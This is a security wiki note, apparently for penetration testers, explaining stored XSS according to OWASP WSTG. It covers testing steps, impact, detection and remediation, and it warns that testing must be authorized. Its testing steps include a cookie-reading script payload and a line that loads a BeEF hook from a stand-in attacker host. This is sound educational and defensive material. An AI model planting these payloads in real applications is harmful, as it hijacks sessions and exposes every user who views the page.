# Stored Cross-Site Scripting

Stored (persistent) XSS is the shape of the vulnerability where the injecting request and the firing request are two different requests, often made by two different people. OWASP tracks this as **WSTG-INPV-02, Testing for Stored Cross-Site Scripting** (WSTG v4.2), and calls it "the most dangerous type" of XSS precisely because of that separation — a victim can be attacked with **no malicious link, no social engineering, and no interaction beyond visiting a page that was already going to render.**

> [!warning] Authorized use only
> A stored payload lands in shared application state — a comment, a ticket, a profile field — and fires for every subsequent viewer, not just you. Never plant a stored payload on a live multi-user application "just to check." Test in a lab or against accounts you fully control, and remove or neutralize anything you store the moment you have evidence.

---

## Overview

Every other XSS variant is defined by *where the script runs*. Stored XSS is defined by *where the payload lives in between*: it is written to persistent storage — a database row, a file, a log, a message queue — by one request, and read back out and rendered by a later, separate request. That gap is what makes it distinct from [[Cross-Site-Scripting(XSS)]]'s other two variants:

- **Reflected XSS** — payload and execution happen in the same request/response round trip; the attacker needs the victim to click a crafted link.
- **DOM-based XSS** ([[DOM-Based-Cross-Site-Scripting]]) — the payload may never touch the server at all; a client-side sink parses attacker-controlled data that arrived via `location`, `document.referrer`, or similar.
- **Stored XSS** — the payload crosses a storage boundary. The person who submits it (the *injecting user*) and the person for whom it executes (the *viewing user*) can be different accounts, different privilege levels, or entirely unrelated to each other.

That store-then-recall shape is also what separates ordinary stored XSS from [[Blind-XSS]]: blind XSS is the *specific case* where the viewing context is one the attacker cannot observe — an admin dashboard, an internal log viewer, a support agent's console — so confirmation depends on an out-of-band callback rather than watching the payload fire yourself. Every blind XSS is stored XSS; not every stored XSS is blind. If you can log in as the viewing user (or as a second test account) and watch the payload execute directly, you are testing ordinary stored XSS and do not need [[XSSHunter-Express-Setup]] or a collaborator-style listener at all — save those for the cases where you genuinely cannot see the sink.

## How It Works

### The two-request shape

```text
Request 1 (inject) : attacker/tester submits data  -> application writes it to storage, unsanitized
   ...time passes, possibly a different session, a different user, a different device...
Request 2 (render)  : any viewer requests the page  -> application reads the stored data back
                                                        and writes it into the response unescaped
                                                     -> browser parses it as markup/script, executes it
```

Because storage sits in between, the vulnerability survives page reloads, new sessions, and — critically — new *users*. A payload planted once keeps firing for every subsequent viewer until the stored record is found and removed, which is why WSTG frames the impact list around scale: hijacking sessions, capturing data viewed by other users, defacement that persists across visits, and reaching internal network segments via a victim's browser (port scanning, intranet requests) that the attacker could never reach directly.

### Where payloads land versus where they fire

The injection point and the render point are frequently different pages entirely, and testing both halves matters:

| Injection surface | Typical render surface |
|---|---|
| Profile "display name" or bio field | Any page listing users — admin panels, comment threads, "who's online" widgets |
| Support ticket subject/body | Agent dashboard, ticket-history export, email notification template |
| Product review or comment | The product page itself, a moderation queue, a "recent activity" feed |
| File upload (filename, EXIF, or the file's own content) | A file browser, a thumbnail generator, a document preview pane |
| HTTP headers logged by the app (`User-Agent`, `Referer`, `X-Forwarded-For`) | An admin-facing request log or analytics dashboard |

WSTG's guidance is to enumerate storage points broadly rather than assuming "user input" means only form fields: user/profile pages, shopping carts, file managers, application settings and preferences, forums, message boards, blog comments, and logs are all named explicitly, and it calls out that **every area an administrator can reach should be tested for stored user data** — that is usually where the highest-privilege render surface is.

### Rendering context still decides the payload

Landing in storage does not change what the sink needs. Once you know a value round-trips through storage, treat the *render* step exactly like reflected XSS: identify whether the output lands in an HTML body, an attribute, a `<script>` block, or a JS string, and pick a payload for that context. [[Generic-XSS-Payloads]] has the catalogue by context; this note is about proving persistence and multi-user reach, not re-deriving payload syntax.

## Finding It

### Black-box

1. **Enumerate every field that gets stored and re-rendered anywhere** — not just where you submitted it. Use the table above as a starting checklist and extend it per application.
2. **Submit a unique, harmless marker** per field (`zqx931-<field-name>`) so you can grep the response for exactly where it reappears, then classify the render context (HTML body / attribute / script).
3. **Re-request the render surface as a second identity.** This is the step that distinguishes stored from reflected: log out and back in as a different test account, or view the admin/moderator surface, and confirm the marker still fires without you resubmitting anything.
4. **Escalate the marker to a real payload** for the context you found, e.g. `"><script>alert(document.cookie)</script>` breaking out of an attribute.
5. **Probe filtering.** WSTG flags a specific tell: if the string `SCRIPT` in your payload comes back replaced by a space or a null character, that is filtering in action, not a coincidence — pivot to the evasion techniques in [[Generic-XSS-Payloads]] and [[Content-Security-Policy-Bypass]] if a CSP is also present.
6. **Weaponize for impact evidence**, not just an `alert()`: inject `<script src=https://attacker.example/hook.js></script>` to pull in a hook framework such as BeEF, which is particularly effective on pages "viewed by many users [with] different privileges" — exactly the shared-storage scenario stored XSS creates.
7. **Check file upload as a storage vector.** If the app lets you upload HTML/TXT content, or lets the client dictate `Content-Type`, flipping an uploaded `.gif`'s content type to `text/html` can make the browser render it as a page. Note the browser inconsistency WSTG calls out: Internet Explorer historically handled MIME types differently from Firefox/Chrome, so cross-browser retest matters here specifically.

### Gray-box

With source access, WSTG's method is: submit special/invalid characters through the normal UI, observe the response, identify what validation exists, then go straight to the source to see whether and how the value is stored, and how it is rendered back out. Grep for the language's raw-input primitives as a starting point (`$_GET`/`$_POST`/`$_REQUEST` in PHP, `Request.QueryString` in ASP, `request.getParameter` in JSP), then trace each one from storage write to render read. See [[XSS-Vulnerable-Code-Analysis]] for worked examples of tracing a sink back to source.

## Impact

- **No victim interaction beyond ordinary use** — the defining severity multiplier over reflected XSS. No link to click, no social engineering.
- **Cross-user and cross-privilege reach.** One injecting account can target every subsequent viewer, including administrators — see [[Blind-XSS]] for the case where that viewer's context is invisible to you.
- **Persistence.** The payload survives until someone finds and deletes the stored record; a scan that only tests reflected inputs will miss it entirely.
- **Compounds with weak output contexts.** A payload landing inside `innerHTML` via a stored value is a stored+DOM hybrid — see [[DOM-Based-Cross-Site-Scripting]] for the sink catalogue.

## Detection

- Log write-then-read pairs where the same raw value is later served to a *different* session ID or account than the one that submitted it, without an intervening encoding step.
- Alert on stored fields containing `<script`, `onerror=`, `javascript:`, or encoded variants, especially in fields with no legitimate reason to hold markup (display names, subjects, filenames).
- Outbound requests from an admin or support-agent browsing session to an unfamiliar external host are the classic sign of a fired blind/stored payload calling home — see [[Blind-XSS]]'s detection notes for the OOB-callback pattern.

## Remediation

1. **Context-aware output encoding at render time, every time the value is displayed** — not just at the point of first submission. A value re-rendered in five places needs encoding in all five.
2. **A restrictive [[Content-Security-Policy]]** as defense-in-depth for the render surfaces you cannot fully control, particularly high-privilege ones like admin dashboards.
3. **Validate and sanitize on write**, but do not rely on it alone — encoding on read is what actually stops the render-time execution regardless of what got stored.
4. **Treat every render surface, including internal/admin tooling, as attacker-reachable.** The internal support console is exactly where WSTG's "no interaction needed" impact is worst.
5. **[[Trusted-Types]]** where the stack supports it, to make risky DOM sinks refuse un-sanitized stored strings at the browser level.

## References

- [OWASP WSTG v4.2 — 4.7.2 Testing for Stored Cross Site Scripting (WSTG-INPV-02)](https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/02-Testing_for_Stored_Cross_Site_Scripting)
- [OWASP Cross-Site Scripting Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet)

## Related

- [[Cross-Site-Scripting(XSS)]] — parent overview and the other two variants (reflected, DOM-based)
- [[Blind-XSS]] — the subtype where the viewing context is invisible to the attacker
- [[DOM-Based-Cross-Site-Scripting]] — sink catalogue for client-side execution, including stored+DOM hybrids
- [[Generic-XSS-Payloads]] — payload catalogue by render context
- [[XSS-Vulnerable-Code-Analysis]] — tracing a sink from source to render in code
- [[Content-Security-Policy]] / [[Content-Security-Policy-Bypass]] — defense-in-depth and its limits
- [[Trusted-Types]] — browser-level enforcement against unsafe DOM sinks
- [[XSSHunter-Express-Setup]] — OOB collector for the blind variant specifically
